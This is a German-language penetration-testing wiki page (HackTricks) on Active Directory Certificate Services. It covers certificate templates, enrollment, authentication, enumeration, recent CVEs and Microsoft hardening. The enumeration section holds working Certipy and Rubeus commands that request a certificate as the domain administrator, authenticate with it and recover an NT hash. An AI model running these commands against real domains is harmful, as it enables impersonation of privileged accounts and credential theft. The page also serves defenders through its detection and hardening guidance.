# <span class="translation-source-anchor" id="ad-certificates"></span>AD-Zertifikate

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Einführung

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Bestandteile eines Zertifikats

- Der **Inhaber** des Zertifikats bezeichnet dessen Eigentümer.
- Ein **öffentlicher Schlüssel** ist einem privat gehaltenen Schlüssel zugeordnet, um das Zertifikat mit seinem rechtmäßigen Inhaber zu verknüpfen.
- Der **Gültigkeitszeitraum**, der durch die Datumsangaben **NotBefore** und **NotAfter** festgelegt wird, gibt die Gültigkeitsdauer des Zertifikats an.
- Eine eindeutige **Seriennummer**, die von der Zertifizierungsstelle (CA) vergeben wird, identifiziert jedes Zertifikat.
- Der **Aussteller** bezeichnet die CA, die das Zertifikat ausgestellt hat.
- **SubjectAlternativeName** ermöglicht zusätzliche Namen für den Inhaber und sorgt so für mehr Flexibilität bei der Identifizierung.
- **Basic Constraints** geben an, ob das Zertifikat für eine CA oder eine Endentität bestimmt ist, und legen Nutzungsbeschränkungen fest.
- **Extended Key Usages (EKUs)** legen über Objektbezeichner (OIDs) die spezifischen Verwendungszwecke des Zertifikats fest, etwa Codesignierung oder E-Mail-Verschlüsselung.
- Der **Signaturalgorithmus** gibt das Verfahren zum Signieren des Zertifikats an.
- Die **Signatur**, die mit dem privaten Schlüssel des Ausstellers erstellt wird, garantiert die Authentizität des Zertifikats.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Besondere Überlegungen

- **Alternative Antragstellernamen (SANs)** erweitern die Anwendbarkeit eines Zertifikats auf mehrere Identitäten – entscheidend für Server mit mehreren Domänen. Sichere Ausstellungsprozesse sind unerlässlich, um Risiken einer Identitätsvortäuschung durch Angreifer zu vermeiden, die die SAN-Angabe manipulieren.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Zertifizierungsstellen (CAs) in Active Directory (AD)

AD CS erkennt CA-Zertifikate in einer AD-Gesamtstruktur über dafür vorgesehene Container an, die jeweils unterschiedliche Aufgaben erfüllen:<sup>[[4]](#references)</sup>

- Der Container **Certification Authorities** enthält vertrauenswürdige Stamm-CA-Zertifikate.
- Der Container **Enrolment Services** enthält Informationen zu Unternehmens-CAs und ihren Zertifikatvorlagen.
- Das Objekt **NTAuthCertificates** enthält CA-Zertifikate, die für die AD-Authentifizierung zugelassen sind.
- Der Container **AIA (Authority Information Access)** erleichtert die Validierung der Zertifikatskette anhand von Zwischen- und Cross-CA-Zertifikaten.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Zertifikatbeschaffung: Ablauf einer Clientzertifikatanforderung

1. Der Anforderungsprozess beginnt damit, dass Clients eine Unternehmens-CA suchen.
2. Nach dem Erzeugen eines öffentlichen und privaten Schlüsselpaares wird eine CSR erstellt, die einen öffentlichen Schlüssel und weitere Angaben enthält.
3. Die Zertifizierungsstelle prüft den CSR anhand der verfügbaren Zertifikatvorlagen und stellt das Zertifikat gemäß den Berechtigungen der Vorlage aus.
4. Nach der Genehmigung signiert die Zertifizierungsstelle das Zertifikat mit ihrem privaten Schlüssel und sendet es an den Client zurück.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Zertifikatvorlagen

Diese in AD definierten Vorlagen legen die Einstellungen und Berechtigungen für die Ausstellung von Zertifikaten fest, darunter zulässige EKUs sowie Rechte zur Registrierung oder Änderung. Sie sind entscheidend für die Verwaltung des Zugriffs auf Zertifikatdienste.<sup>[[4]](#references)</sup>

**Die Schemaversion der Vorlage ist wichtig.** Älteren **v1** -Vorlagen (zum Beispiel der integrierten Vorlage **WebServer** ) fehlen mehrere moderne Steuerungsmöglichkeiten zur Durchsetzung von Vorgaben. Die Forschung zu **ESC15/EKUwu** zeigte, dass bei **v1-Vorlagen** ein Antragsteller **Anwendungsrichtlinien/EKUs** in den CSR einbetten kann, die gegenüber den in der Vorlage konfigurierten EKUs **bevorzugt werden** . Dadurch lassen sich mit bloßen Registrierungsrechten Zertifikate für die Clientauthentifizierung, für Registrierungsagenten oder zum Signieren von Code ausstellen. Bevorzugen Sie **v2/v3-Vorlagen**, entfernen oder ersetzen Sie die v1-Standardvorlagen und beschränken Sie EKUs strikt auf den vorgesehenen Zweck.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Zertifikatregistrierung

Der Registrierungsprozess für Zertifikate wird von einem Administrator eingeleitet, der **eine Zertifikatvorlage erstellt**. Diese wird anschließend von einer Unternehmenszertifizierungsstelle (CA) **veröffentlicht** . Dadurch steht die Vorlage für die Registrierung durch Clients zur Verfügung. Dazu wird der Name der Vorlage in das Feld `certificatetemplates` eines Active-Directory-Objekts eingetragen.<sup>[[4]](#references)</sup>

Damit ein Client ein Zertifikat beantragen kann, müssen ihm **Registrierungsrechte** gewährt werden. Diese Rechte sind durch Sicherheitsbeschreibungen für die Zertifikatvorlage und die Unternehmenszertifizierungsstelle selbst festgelegt. Damit ein Antrag erfolgreich ist, müssen die Berechtigungen an beiden Stellen gewährt werden.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Registrierungsrechte für Vorlagen

Diese Rechte werden über Zugriffskontrolleinträge (ACEs) festgelegt, in denen Berechtigungen wie die folgenden aufgeführt sind:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** - und **Certificate-AutoEnrollment** -Rechte, jeweils einer bestimmten GUID zugeordnet.
- **ExtendedRights**, die alle erweiterten Berechtigungen gewähren.
- **FullControl/GenericAll**, die uneingeschränkte Kontrolle über die Vorlage gewähren.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Registrierungsrechte für Unternehmenszertifizierungsstellen

Die Rechte der Zertifizierungsstelle sind in ihrer Sicherheitsbeschreibung aufgeführt, die über die Verwaltungskonsole der Zertifizierungsstelle zugänglich ist. Einige Einstellungen ermöglichen sogar Benutzern mit geringen Berechtigungen den Fernzugriff, was ein Sicherheitsrisiko darstellen kann.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Zusätzliche Ausstellungskontrollen

Es können bestimmte Kontrollen gelten, zum Beispiel:<sup>[[4]](#references)</sup>

- **Genehmigung durch einen Manager**: Versetzt Anträge in einen ausstehenden Status, bis ein Zertifikatmanager sie genehmigt.
- **Registrierungsagenten und autorisierte Signaturen**: Legen die erforderliche Anzahl an Signaturen für einen CSR sowie die erforderlichen OIDs für Anwendungsrichtlinien fest.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Methoden zur Beantragung von Zertifikaten

Zertifikate können angefordert werden über:<sup>[[4]](#references)</sup>

1. **Windows Client Certificate Enrollment Protocol** (MS-WCCE) über DCOM-Schnittstellen.
2. **ICertPassage Remote Protocol** (MS-ICPR) über Named Pipes oder TCP/IP.
3. Die **Weboberfläche für die Zertifikatanforderung** mit installierter Rolle „Zertifizierungsstellen-Webregistrierung“.
4. Der **Certificate Enrollment Service** (CES) in Verbindung mit dem Dienst „Certificate Enrollment Policy“ (CEP).
5. Der **Network Device Enrollment Service** (NDES) für Netzwerkgeräte über das Simple Certificate Enrollment Protocol (SCEP).

Windows-Benutzer können Zertifikate auch über die grafische Benutzeroberfläche (`certmgr.msc` oder `certlm.msc`) oder Befehlszeilentools (`certreq.exe` oder den PowerShell-Befehl `Get-Certificate`) anfordern.

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Zertifikatauthentifizierung

Active Directory (AD) unterstützt die Zertifikatauthentifizierung, hauptsächlich mithilfe der Protokolle **Kerberos** und **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Kerberos-Authentifizierungsprozess

Beim Kerberos-Authentifizierungsprozess wird die Anforderung eines Benutzers nach einem Ticket Granting Ticket (TGT) mit dem **privaten Schlüssel** des Benutzerzertifikats signiert. Diese Anforderung wird vom Domänencontroller mehreren Prüfungen unterzogen, darunter der **Gültigkeit**, dem **Pfad** und dem **Sperrstatus** des Zertifikats. Zu den Prüfungen gehört auch die Verifizierung, dass das Zertifikat aus einer vertrauenswürdigen Quelle stammt, sowie die Bestätigung, dass der Aussteller im **NTAUTH-Zertifikatspeicher** vorhanden ist. Erfolgreiche Prüfungen führen zur Ausstellung eines TGT. Das AD-Objekt **`NTAuthCertificates`** unter:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

ist zentral für die Herstellung von Vertrauen bei der Zertifikatauthentifizierung.<sup>[[4]](#references)</sup>

Seit der Einführung von **KB5014754** geht es bei der modernen Kerberos-Zertifikatauthentifizierung vor allem um die **Stärke der Zuordnung**, nicht nur um EKUs.<sup>[[2]](#references)</sup> In gehärteten Gesamtstrukturen gilt:

- Ein Zertifikat, das nur einen **UPN/DNS-SAN** enthält, reicht für die Anmeldung möglicherweise nicht mehr aus.
- Der KDC bevorzugt eine **starke Bindung**, typischerweise die **SID-Sicherheitserweiterung** (`1.3.6.1.4.1.311.25.2`) oder eine starke explizite Zuordnung in `altSecurityIdentities`.
- Fehlt dem Zertifikat eine starke Zuordnung, protokollieren DCs im Kompatibilitätsmodus **Kdcsvc-Ereignis-ID 39/41** und verweigern im Erzwingungsmodus die Authentifizierung.
- Bei gemischten Angriffspfaden sind **ESC9/ESC16** relevant, da sie die SID-Erweiterung aus ausgestellten Zertifikaten entfernen. Angreifer verlassen sich dann auf explizite Zuordnungen oder SAN-URL-SID-Formate, sofern der Angriffspfad diese unterstützt.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Schannel-Authentifizierung (Secure Channel)

Schannel ermöglicht sichere TLS/SSL-Verbindungen. Während des Handshakes legt der Client ein Zertifikat vor, das bei erfolgreicher Prüfung den Zugriff autorisiert.<sup>[[5]](#references)</sup> Die Zuordnung eines Zertifikats zu einem AD-Konto kann unter anderem über die Kerberos-Funktion **S4U2Self** oder den **alternativen Antragstellernamen (SAN)** des Zertifikats erfolgen.<sup>[[4]](#references)</sup>

Schannel ist auch die praktische Ausweichlösung, wenn **PKINIT** nicht verfügbar ist. Wenn ein Domänencontroller beispielsweise über kein geeignetes **Smart-Card-Anmeldezertifikat** verfügt, schlagen `certipy auth`/PKINIT-Tools möglicherweise beim Abrufen eines TGT fehl. Dasselbe Zertifikat kann jedoch weiterhin für die Authentifizierung und LDAP-Vorgänge über **LDAPS** oder **LDAP StartTLS** verwendet werden.

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Aufzählung der AD-Zertifikatdienste

Die Zertifikatdienste von AD lassen sich mithilfe von LDAP-Abfragen enumerieren. Dabei werden Informationen über **unternehmensweite Zertifizierungsstellen (CAs)** und deren Konfigurationen offengelegt. Dies ist für alle in der Domäne authentifizierten Benutzer ohne besondere Berechtigungen zugänglich.<sup>[[4]](#references)</sup> Tools wie **[Certify](https://github.com/GhostPack/Certify)** und **[Certipy](https://github.com/ly4k/Certipy)** werden zur Enumeration und Schwachstellenbewertung in AD-CS-Umgebungen verwendet.<sup>[[6]](#references)</sup>

Zu den Befehlen für die Verwendung dieser Tools gehören:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Certify-Enumerationsoptionen und PKINIT mit Rubeus

Die folgenden Varianten des Certify-Befehls behalten ihre jeweils eigenen Filter und Ausgabeoptionen bei.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus kann für die PKINIT-Authentifizierung auch ein passwortgeschütztes PFX-Zertifikat verwenden und ein TGT anfordern. Der optionale Schalter `/getcredentials` fordert ein U2U-Dienstticket an und versucht, den NT-Hash des Kontos wiederherzustellen:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Informationen zum Missbrauch von Vorlagen und CAs speziell im Zusammenhang mit ESC finden Sie unter [Domäneneskalation über AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Aktuelle Sicherheitslücken und Sicherheitsupdates (2022–2025)

| Jahr | ID / Name | Auswirkungen | Wichtigste Erkenntnisse |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – „Certifried“ / ESC6 | *Rechteausweitung* durch das Spoofing von Zertifikaten für Computerkonten während PKINIT. | Der Patch ist in den Sicherheitsupdates vom **10. Mai 2022** enthalten. Überwachungs- und Kontrollen für eine strikte Zuordnung wurden mit **KB5014754** eingeführt; Umgebungen sollten sich inzwischen im Modus *Vollständige Erzwingung* befinden.  |
| 2023 | **CVE-2023-35350 / 35351** | *Remotecodeausführung* in den Rollen AD-CS-Webregistrierung (certsrv) und CES. | Öffentlich verfügbare PoCs sind rar, aber die anfälligen IIS-Komponenten sind häufig intern erreichbar. Der Patch wurde am **Patch Tuesday im Juli 2023** veröffentlicht.  |
| 2024 | **CVE-2024-49019** – „EKUwu“ / ESC15 | Bei **Vorlagen der Version 1** kann ein Anforderer mit Registrierungsrechten **Anwendungsrichtlinien/EKUs** in die CSR einbetten, die Vorrang vor den EKUs der Vorlage haben. Dadurch können Zertifikate für die Clientauthentifizierung, den Registrierungsagenten oder die Codesignierung erstellt werden. | Der Patch wurde am **12. November 2024** veröffentlicht. Ersetzen Sie Vorlagen der Version 1 (z. B. die standardmäßige WebServer-Vorlage) oder lösen Sie diese ab, beschränken Sie EKUs auf den vorgesehenen Zweck und schränken Sie die Registrierungsrechte ein. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Microsoft-Härtungszeitachse (KB5014754)

Microsoft führte eine dreistufige Einführung ein (Kompatibilität → Überwachung → Erzwingung), um die Kerberos-Zertifikatauthentifizierung von schwachen impliziten Zuordnungen wegzuführen. Seit dem **11. Februar 2025** wechseln Domänencontroller automatisch zu **Vollständige Erzwingung** , wenn der Registrierungswert `StrongCertificateBindingEnforcement` nicht festgelegt ist. Microsoft hat die Zeitachse später aktualisiert, sodass bis zum Sicherheitsupdate vom **9. September 2025** eine Rückkehr zum Kompatibilitätsmodus möglich bleibt.<sup>[[2]](#references)</sup> Administratoren sollten:

1. Alle DCs und AD-CS-Server aktualisieren (Mai 2022 oder später).
2. Während der Phase *Überwachung* Ereignis-IDs 39/41 auf schwache Zuordnungen überwachen.
3. Clientauthentifizierungszertifikate mit der neuen **SID-Erweiterung** neu ausstellen oder vor der Erzwingung, die schwache Zuordnungen blockiert, starke manuelle Zuordnungen konfigurieren.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Hinweise für Betreiber gehärteter Gesamtstrukturen

- **ESC1/ESC6 allein erzählen in Umgebungen ab 2025 nicht mehr die ganze Geschichte.** Wenn Sie ein Zertifikat für einen anderen Prinzipal anfordern, benötigen Sie in der Regel auch einen starken Zuordnungsnachweis, etwa die SID-Erweiterung oder eine explizite Zuordnung.
- **ESC15 (EKUwu)** ist vor allem in Umgebungen ohne aktuelle Patches relevant, da damit harmlose **v1** -Vorlagen wie **WebServer** durch das Einschleusen von **Anwendungsrichtlinien** in Zertifikate umgewandelt werden, die zur Authentifizierung oder als Registrierungsagent verwendet werden können. Kerberos PKINIT wertet EKUs weiterhin aus, aber **LDAP Schannel** berücksichtigt ebenfalls Anwendungsrichtlinien, weshalb LDAP-basierter Missbrauch weiterhin relevant ist.<sup>[[1]](#references)</sup>
- **ESC16** ist eine CA-weite Einstellung: Deaktiviert die CA die SID-Sicherheitserweiterung global, greifen bei jedem ausgestellten Zertifikat schwächere Zuordnungsverfahren, sofern die Angriffskette nicht über ein anderes unterstütztes Format eine SID einschleust.
- **Die ESC7-Berechtigungen sind voneinander zu unterscheiden:** Eine CA-Berechtigung `ManageCA` kann Änderungen an Einstellungen wie `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6) ermöglichen, während `ManageCertificates` die Genehmigung von Anforderungen regelt. Eine explizite Verweigerung von Zertifikatsmanagerrechten kann diesen Genehmigungsweg blockieren, selbst wenn ebenfalls eine Zulassen-Regel vorhanden ist. Prüfen Sie die effektive CA-ACL, bevor Sie Einstellungen und Vorlagen miteinander verknüpfen. Siehe [Microsofts Bewertung von CA-ACLs](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Verbesserungen bei Erkennung und Härtung

* **Der AD-CS-Sensor von Defender für Identität (2023–2024)** zeigt jetzt Bewertungen des Sicherheitsstatus für ESC1–ESC8/ESC11 an und generiert Echtzeitwarnungen wie *„Ausstellung eines Domänencontrollerzertifikats für einen Nicht-Domänencontroller“* (ESC8) und *„Zertifikatregistrierung mit beliebigen Anwendungsrichtlinien verhindern“* (ESC15). Stellen Sie sicher, dass Sensoren auf allen AD-CS-Servern bereitgestellt sind, damit Sie von diesen Erkennungsfunktionen profitieren.<sup>[[3]](#references)</sup>
* Deaktivieren oder beschränken Sie die Option **„In der Anforderung angeben“** auf allen Vorlagen. Bevorzugen Sie explizit definierte SAN-/EKU-Werte.
* Entfernen Sie **Beliebiger Zweck** oder **Keine EKU** aus Vorlagen, sofern dies nicht unbedingt erforderlich ist (behebt ESC2-Szenarien).
* Verlangen Sie für sensible Vorlagen (z. B. WebServer/CodeSigning) eine **Genehmigung durch den Manager** oder dedizierte Workflows für Registrierungsagenten.
* Beschränken Sie die Webregistrierung (`certsrv`) sowie CES-/NDES-Endpunkte auf vertrauenswürdige Netzwerke oder schützen Sie sie durch Clientzertifikatauthentifizierung.
* Erzwingen Sie die Verschlüsselung der RPC-Registrierung (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`), um ESC11 (RPC-Relay) abzumildern. Das Flag ist **standardmäßig aktiviert**, wird jedoch für ältere Clients häufig deaktiviert, wodurch das Relay-Risiko erneut entsteht.
* Sichern Sie **auf IIS basierende Registrierungsendpunkte** (CES/Certsrv): Deaktivieren Sie NTLM, sofern möglich, oder verlangen Sie HTTPS + Extended Protection, um ESC8-Relays zu verhindern.

Bewerten Sie ESC11 auf dem Host, auf dem die CA ausgeführt wird. Dabei kann es sich um einen Domänenmitgliedsserver statt um einen Domänencontroller handeln. Lesen Sie `InterfaceFlags` der aktiven CA unter `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration` aus. Ein nicht lesbarer oder fehlender Wert bedeutet ein unbekanntes Ergebnis und ist kein Beleg dafür, dass die RPC-Verschlüsselung deaktiviert ist. Ein nicht gesetztes Bit `IF_ENFORCEENCRYPTICERTREQUEST` ist ein Hinweis auf eine Konfiguration, der noch einen erreichbaren RPC-Registrierungsendpunkt, erzwingbare Anmeldeinformationen und eine verwendbare Zertifikatvorlage voraussetzt. Bei ESC8 reicht eine HTTP-NTLM-Challenge allein nicht aus: Bestätigen Sie, dass ein funktionierender Registrierungsendpunkt vorhanden ist.

---

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [EKUwu: Nicht einfach ein weiterer AD-CS-ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Änderungen bei der zertifikatbasierten Authentifizierung auf Windows-Domänencontrollern](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Sicherheitsstatusbewertungen für Zertifikate – Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Missbrauch der Active Directory Certificate Services](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Was ist die SSL/TLS-Clientauthentifizierung und wie funktioniert sie?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
